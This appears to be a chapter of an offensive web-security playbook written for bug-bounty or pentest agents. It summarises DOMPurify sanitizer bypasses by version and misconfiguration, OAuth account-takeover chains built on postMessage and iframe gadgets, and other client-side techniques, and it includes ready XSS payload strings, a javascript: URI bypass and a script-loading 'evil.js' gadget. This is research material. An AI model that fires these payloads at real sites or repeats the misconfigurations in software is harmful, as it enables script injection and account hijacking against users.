# 15 — Researchers' playbook (distilled from primary write-ups, read 2026-12)

## Mizu — DOMPurify bypasses & misconfigurations (Top 10 2024 #5; part 2 Feb 2025)
**Version first:** in the target's JS find DOMPurify (search the bundle for `<!-->` or `\x3c!--\x3e` near `sanitize`), read
`DOMPurify.version`, break on `sanitize` to see the input AND config (each call may differ).
- ≤ 3.1.0 / 3.1.1 / ≤ 3.1.2: mXSS via node flattening (nesting depth limits: browsers 512, DOMPurify fix 255), nested-form
  reordering, "elevator" (`<button>`/`<dd>`/`<li>` popping the open-element stack across namespaces), DOM-clobbered `__depth`
  (`<form id=f><input name=parentNode>`). Fixed 3.1.3 (removes attributes containing comment patterns).
- **Double parse:** any `sanitize → innerHTML → re-parse` or `sanitize(sanitize(x))` (e.g. old mermaid) re-opens mXSS. Example:
  ```
  ${"<form><h1></form><table><form></form></table></form></table></h1></form>".repeat(510)}
  <math><mi><style><!--</style><style id="--></style></mi></math><img src='x' onerror='alert(1)'>"></style></mi></math>
  ```
**Misconfigurations that work on the LATEST version** (grep the JS):
| pattern | why | payload shape |
|---|---|---|
| `ADD_TAGS`/`ALLOWED_TAGS` with script, `ADD_ATTR` with `on*` | opted in | direct |
| sparse `ALLOWED_ATTR` but data-/aria- default on + rails-ujs | ujs executes | `<a data-remote="true" data-method="get" data-type="script" href="evil.js">` |
| unanchored `ALLOWED_URI_REGEXP` / `ADD_URI_SAFE_ATTR: ["href"]` | javascript: passes | `javascript:alert(1)//https://allowed` |
| server-side sanitize, output inside raw-text element | context mismatch | `<div id="</textarea><img src=x onerror=alert()>">` (also iframe, noscript, xmp, noembed, noframes) |
| `.replace/.replaceAll` on sanitized output (TinyMCE CVE-2023-48219) | stripping builds `</style>` | `x<style><\uFEFF/style><\uFEFFimg src=x onerror=alert()></style>` + strip U+FEFF |
| jQuery ≤ 3.4.1 `.html(DOMPurify.sanitize(x))` | jQuery rewrites `/>` (CVE-2020-11022) | nested svg/style |
| hooks: `forceKeepAttr` (≤3.1.5, 3.1.7), `setAttribute` inside `uponSanitizeAttribute`, replace/toUpperCase in `afterSanitizeAttributes` (`'ﬆ'.toUpperCase()` → `ST`), node moves in `beforeSanitizeElements` | values never re-checked | hook-specific |
| `SAFE_FOR_XML: false` | attribute regex skipped | comment-in-attribute |
| two sanitize outputs where one input clobbers the other's container id (≤3.1.2) | namespace confusion | `{"data1":"<svg id='data2'></svg>","data2":"x<style><!--</style><a id='--&gt;<title><img src=x onerror=alert()>'>"}` |
| server DOMPurify on happy-dom < 15.10.0 | not jsdom | `a<x><img onerror='alert()'></x>` |
Test each in Chrome AND Firefox — several primitives are engine-specific.

## Frans Rosén — postMessage & "Dirty Dancing" (Top 10 2022 #1)
Account takeover without XSS on the target: break the OAuth flow so the code/token STAYS in the URL (invalid `state`,
`response_type=code,id_token`/`code+id_token` moving the code to the fragment, `response_mode` switch, redirect_uri case/path/
param tricks), landing on a page with a URL-leaking gadget:
1. postMessage listener with weak origin check that sends back `location.href` (enumerate listeners in every frame — postMessage-tracker style; send a probe message from your window);
2. an iframe on the landing page with XSS on a sandbox/third-party domain reading the parent URL (`window.name` relays);
3. third-party "storage iframes" (analytics) saving the URL to their origin's localStorage readable by you.
For the xss-agent: weak postMessage listeners and third-party script XSS are worth more as OAuth-leak gadgets — record them as
leads "postMessage gadget → possible OAuth ATO (human/auth)". Write the chain; the human tests login flows.

## Other recent client-side techniques worth knowing (Top 10 2024/2025)
- **PDF.js CVE-2024-4367** (Thomas Rinsma): arbitrary JS in PDF.js < 4.2.67 via font matrix — apps embedding PDF.js to show
  user-uploaded PDFs (`pdf.worker`, `isEvalSupported`) → upload a crafted PDF to YOUR object; check the version first.
- **Cookie tossing** (Elliot Ward): XSS/self-XSS on ANY subdomain can set cookies for the parent domain → hijack OAuth flows
  on the main app; raises "subdomain XSS" severity.
- **DoubleClickjacking** (Paulos Yibelo): double-click timing swaps the window under the cursor — bypasses X-Frame-Options/
  SameSite; for OAuth "Authorize" buttons. Note-only for xss-agent (human decides).
- **XS-leaks** (Salvatore Abello: connection-pool redirect hostname leak; Takeshi Kaneko: cross-site ETag length leak) →
  chapter 10; report only with a concrete secret leaked.
- **Unicode normalization** (Barnett, 2025 #4): filters see `＜script＞`, later normalization makes `<script>` — try fullwidth
  and compatibility characters when a WAF/filter blocks ASCII.
